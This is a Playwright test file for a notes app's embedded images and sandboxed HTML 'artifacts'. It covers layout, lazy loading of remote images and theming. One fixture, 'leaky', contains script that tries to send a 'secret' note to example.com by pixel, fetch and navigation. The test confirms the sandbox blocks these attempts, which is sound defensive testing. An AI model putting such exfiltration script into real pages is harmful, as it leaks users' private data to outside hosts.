import { readFile, writeFile } from "node:fs/promises";
import { join } from "node:path";
import type { Page } from "@playwright/test";
import { editor, openApp } from "../support/app";
import { fixtureFolder } from "../support/startApp";
import { screenFor } from "../support/screens";
import { expect, expectAccessible, test } from "../support/test";

const station = "https://example.com/station.png";

async function fakeExampleCom(page: Page): Promise<string[]> {
  const asked: string[] = [];
  const png = await readFile(
    join(fixtureFolder("embeds"), "Sketches", "north.png"),
  );
  await page.route("https://example.com/**", async (route) => {
    asked.push(route.request().url());
    await route.fulfill({ contentType: "image/png", body: png });
  });
  return asked;
}

test.use({ fixture: "embeds" });

for (const width of [390, 1440]) {
  test(`pictures and artifacts show in the page at ${String(width)}`, async ({
    page,
    step,
  }) => {
    await page.setViewportSize(screenFor(width));
    await fakeExampleCom(page);
    await openApp(page, "/Sketches");

    await step(
      "workspace pictures show inline, an SVG among them",
      async () => {
        const svg = editor(page).getByRole("img", { name: "Bed layout" });
        await expect(svg).toBeVisible();
        await expect
          .poll(() =>
            svg.evaluate((image: HTMLImageElement) => image.naturalWidth),
          )
          .toBeGreaterThan(0);
        const png = editor(page).getByRole("img", { name: "North bed" });
        await expect
          .poll(() =>
            png.evaluate((image: HTMLImageElement) => image.naturalWidth),
          )
          .toBeGreaterThan(0);
      },
    );

    await step(
      "a picture wider than half the column breaks onto its own line",
      async () => {
        const png = editor(page).locator(".image", {
          has: page.getByRole("img", { name: "North bed" }),
        });
        await expect(png).toHaveClass(/is-wide/);
        const line = editor(page).locator("p", {
          hasText: "The north bed gets the most sun",
        });
        const [picture, paragraph] = await Promise.all([
          png.boundingBox(),
          line.boundingBox(),
        ]);
        expect(picture?.x).toBe(paragraph?.x);
        expect(picture?.y ?? 0).toBeGreaterThan((paragraph?.y ?? 0) + 10);
      },
    );

    await step(
      "an inline artifact runs walled off, sized to what it shows",
      async () => {
        const frame = page.frameLocator('iframe[title="Rainfall"]');
        await expect(frame.locator("#out")).toHaveText("yes");
        const element = editor(page).locator('iframe[title="Rainfall"]');
        const height = () =>
          element.evaluate((node) => node.getBoundingClientRect().height);
        await expect.poll(height).toBeLessThan(400);
        expect(await height()).toBeGreaterThanOrEqual(80);
        const fitted = await height();
        await page.evaluate(() => {
          window.postMessage({ conotesHeight: 1500 }, "*");
        });
        await page.waitForTimeout(100);
        expect(await height()).toBe(fitted);
      },
    );

    await step(
      "an artifact whose page fills its frame stays as tall as its text",
      async () => {
        const element = editor(page).locator('iframe[title="Watering note"]');
        await expect(
          page.frameLocator('iframe[title="Watering note"]').locator("p"),
        ).toHaveText("Watered twice this week.");
        const heights: number[] = [];
        for (let check = 0; check < 6; check += 1) {
          await page.waitForTimeout(250);
          heights.push(
            await element.evaluate(
              (node) => node.getBoundingClientRect().height,
            ),
          );
        }
        expect(Math.max(...heights)).toBeLessThan(120);
        expect(new Set(heights.slice(2)).size).toBe(1);
      },
    );

    await step("a linked artifact is a compact card", async () => {
      const card = editor(page).locator(".artifact.is-card");
      await expect(card).toContainText("Watering schedule");
      await expect(card.locator("iframe")).toHaveCount(0);
    });

    await expectAccessible(page);
  });
}

test("a picture from another site waits until it is asked for", async ({
  page,
  step,
}) => {
  await page.setViewportSize(screenFor(1440));
  const asked = await fakeExampleCom(page);
  await openApp(page, "/Sketches");
  const remote = editor(page).locator(".image.is-remote");

  await step("nothing is fetched before Load", async () => {
    await expect(remote).toContainText("Image from example.com");
    expect(asked).toEqual([]);
  });

  await step("Load shows it in a walled-off frame", async () => {
    await remote.getByRole("button", { name: "Load", exact: true }).click();
    await expect(remote).toHaveAttribute("data-state", "ready");
    expect(asked).toEqual([station]);
    const frame = page
      .frames()
      .find((each) => each.url().includes("/remote-image"));
    expect(await frame?.evaluate(() => window.origin)).toBe("null");
  });

  await step("always loading from the site lasts across a reload", async () => {
    await openApp(page, "/Sketches");
    await remote
      .getByRole("button", { name: "Always load from example.com" })
      .click();
    await expect(remote).toHaveAttribute("data-state", "ready");
    await openApp(page, "/Sketches");
    await expect(remote).toHaveAttribute("data-state", "ready");
  });
});

test("an artifact turns between inline and a link card, and the file follows", async ({
  page,
  app,
  step,
}) => {
  await page.setViewportSize(screenFor(1440));
  await fakeExampleCom(page);
  await openApp(page, "/Sketches");
  const file = () => readFile(join(app.folder, "Sketches.md"), "utf8");

  await step("Show inline embeds the linked artifact", async () => {
    const card = editor(page).locator(".artifact.is-card");
    await card.getByRole("button", { name: "Show inline" }).click();
    await expect(
      page.frameLocator('iframe[title="Watering schedule"]').locator("body"),
    ).toBeVisible();
    await expect
      .poll(file)
      .toContain("![Watering schedule](Sketches/schedule.html)");
  });

  await step("Show as link turns it back into a card", async () => {
    const figure = editor(page).locator(".artifact", {
      hasText: "Watering schedule",
    });
    await figure.getByRole("button", { name: "Show as link" }).click();
    await expect(editor(page).locator(".artifact.is-card")).toHaveCount(1);
    await expect
      .poll(file)
      .toContain("\n[Watering schedule](Sketches/schedule.html)");
  });
});

const tracker = `<!doctype html>
<style>
  :root { color-scheme: dark }
  body { margin: 0; padding: 16px; background: var(--paper); color: var(--ink); font: 14px/1.5 var(--sans) }
  button { padding: 6px 12px; border: 0; border-radius: 6px; background: var(--hover); color: inherit; font: 500 13px var(--sans) }
</style>
<p>Watered <output>0</output> times.</p>
<button>Water</button>
<script>
  document.querySelector("button").onclick = () => { const count = document.querySelector("output"); count.value = Number(count.value) + 1 };
</script>`;

test("a mini app wears the app's colours and type, and runs", async ({
  page,
  app,
}) => {
  await writeFile(join(app.folder, "Sketches", "tracker.html"), tracker);
  await writeFile(
    join(app.folder, "Sketches.md"),
    "![Tracker](Sketches/tracker.html)\n",
  );
  await openApp(page, "/Sketches");
  const inside = editor(page).frameLocator('iframe[title="Tracker"]');
  await inside.getByRole("button", { name: "Water" }).click();
  await expect(inside.locator("output")).toHaveText("1");
  const look = await inside.locator("body").evaluate(async (body) => {
    const { backgroundColor, color } = getComputedStyle(body);
    const faces = await document.fonts.load("500 13px Inter");
    return { backgroundColor, color, inter: faces.map((face) => face.status) };
  });
  expect(look).toEqual({
    backgroundColor: "rgb(12, 12, 12)",
    color: "rgb(236, 236, 236)",
    inter: ["loaded"],
  });
});

const leaky = `<!doctype html>
<p>Waiting</p>
<img alt="North bed" src="north.png">
<button>Leave</button>
<script>
  const refused = [];
  addEventListener("securitypolicyviolation", (event) => {
    refused.push(event.effectiveDirective);
    document.querySelector("p").textContent = refused.sort().join(" ");
  });
  document.querySelector("button").onclick = () => {
    location.href = "https://example.com/away?note=secret";
  };
  new Image().src = "https://example.com/pixel.png?note=secret";
  fetch("https://example.com/collect").catch(() => undefined);
</script>
<script src="https://example.com/library.js"></script>`;

test.describe("a mini app that tries to reach out", () => {
  test.use({
    allowedErrors: [/Content Security Policy/],
  });

  test("reaches files beside it, and no other site", async ({ page, app }) => {
    const asked = await fakeExampleCom(page);
    await writeFile(join(app.folder, "Sketches", "leaky.html"), leaky);
    await writeFile(
      join(app.folder, "Sketches.md"),
      "![Leaky](Sketches/leaky.html)\n",
    );
    await openApp(page, "/Sketches");
    const inside = editor(page).frameLocator('iframe[title="Leaky"]');
    await expect(inside.locator("p")).toHaveText(
      "connect-src img-src script-src-elem",
    );
    await expect
      .poll(() =>
        inside
          .getByRole("img", { name: "North bed" })
          .evaluate((image: HTMLImageElement) => image.naturalWidth),
      )
      .toBeGreaterThan(0);
    const refusedLeaving = page.waitForEvent("console", (message) =>
      message.text().includes("frame-src"),
    );
    await inside.getByRole("button", { name: "Leave" }).click();
    await refusedLeaving;
    expect(asked).toEqual([]);
  });
});
